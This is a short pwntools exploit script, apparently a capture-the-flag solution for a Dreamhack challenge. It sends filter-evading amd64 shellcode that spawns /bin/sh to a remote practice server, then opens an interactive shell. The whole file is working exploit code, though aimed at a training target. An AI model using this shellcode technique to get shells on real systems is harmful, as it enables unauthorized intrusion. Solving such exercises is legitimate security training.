from pwn import *

# 64비트 환경 설정
context.arch = 'amd64'

#p = process('./main')
p = remote('host3.dreamhack.games', 8358)

# 필터를 우회하는 쉘코드
# lea(0x8d)와 push/pop을 사용하여 mov를 대체
shellcode = asm("""
    lea rdi, [rip + binsh]
    push 59
    pop rax
    syscall
binsh:
    .string "/bin/sh"
""")


# 쉘코드 전송
p.sendafter("Give me your shellcode > ", shellcode)

p.interactive()
